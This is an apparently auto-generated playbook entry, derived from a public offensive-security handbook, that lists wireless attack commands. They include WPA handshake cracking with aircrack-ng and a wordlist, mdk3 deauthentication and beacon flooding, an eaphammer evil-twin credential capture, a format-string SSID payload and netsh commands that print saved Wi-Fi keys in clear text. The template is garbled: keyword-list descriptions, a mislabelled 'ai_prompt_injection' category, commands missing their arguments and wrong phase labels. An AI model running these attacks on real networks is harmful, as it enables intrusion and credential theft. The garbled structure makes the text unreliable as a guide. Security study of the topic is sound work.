# Wireless Attacks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-266B2C51E6A8912C`
> Repository: 0xsyr0/Awesome-Cybersecurity-Handbooks
> Original path: handbooks/06_wireless_attacks.md
> Source: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/06_wireless_attacks.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Aircrack-ng airodump-ng airmon-ng ALFA AWUS036ACH Apple Wi-Fi Evil SSID eaphammer iw mdk3 Microsoft Windows pcapFilter.sh Wi-Fi Example Attack wpa_supplicant WPS-PSK Example Attack

## Concept

Aircrack-ng airodump-ng airmon-ng ALFA AWUS036ACH Apple Wi-Fi Evil SSID eaphammer iw mdk3 Microsoft Windows pcapFilter.sh Wi-Fi Example Attack wpa_supplicant WPS-PSK Example Attack

## Objective

Reproduce the documented solution for Wireless Attacks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Aircrack-ng
- airodump-ng
- airmon-ng
- ALFA AWUS036ACH

## Tools

python, file, tshark, openssl, responder

## Phases

### analysis: Aircrack-ng

Perform the documented Aircrack-ng step.

```bash
tshark -F pcap -r .pcapng -w .pcap
aircrack-ng -w /usr/share/wordlists/rockyou.txt .pcap
```

### exfiltration: airodump-ng

Perform the documented airodump-ng step.

```bash
sudo airodump-ng mon
```

### analysis: airmon-ng

Perform the documented airmon-ng step.

```bash
sudo airmon-ng check kill
sudo airmon-ng start 
sudo airmon-ng stop
```

### analysis: ALFA AWUS036ACH

Perform the documented ALFA AWUS036ACH step.

**Expected:** $ sudo apt-get install realtek-rtl88xxau-dkms

### analysis: Apple Wi-Fi Evil SSID

Perform the documented Apple Wi-Fi Evil SSID step.

**Expected:** %p%s%s%s%s%n

### analysis: Import Certificates

Perform the documented Import Certificates step.

```bash
python3 ./eaphammer --cert-wizard import --server-cert /PATH/TO/CERTIFICATE/.crt --ca-cert /PATH/TO/CERTIFICATE/.crt --private-key /PATH/TO/KEY/.key --private-key-passwd
```

### exploitation: Evil Twin Attack

Perform the documented Evil Twin Attack step.

```bash
python3 ./eaphammer -i  --auth wpa-eap --essid  --creds --negotiate balanced
```

### exploitation: Evil Twin Attack (command 2)

Perform the documented Evil Twin Attack step.

```bash
airdecap-ng -e  -p  .cap
```

### analysis: iw

Perform the documented iw step.

```bash
iwconfig
iw  scan
```

### analysis: mdk3

https://github.com/charlesxsh/mdk3-master

```bash
sudo mdk3 mon d -c 
sudo mdk3 mon d 
sudo mdk3 mon b
```

### analysis: List Profiles

Perform the documented List Profiles step.

```bash
PS C:\> netsh wlan show profiles
```

### exfiltration: Extract Passwords

Perform the documented Extract Passwords step.

```bash
PS C:\> netsh wlan show profile name="" key=clear
```

## Source

- Repository: `0xsyr0/Awesome-Cybersecurity-Handbooks`
- Path: `handbooks/06_wireless_attacks.md`
- Commit: `c5672bdd871a4f128abb237eaf677770874d5651`
- URL: https://github.com/0xsyr0/Awesome-Cybersecurity-Handbooks/blob/c5672bdd871a4f128abb237eaf677770874d5651/handbooks/06_wireless_attacks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
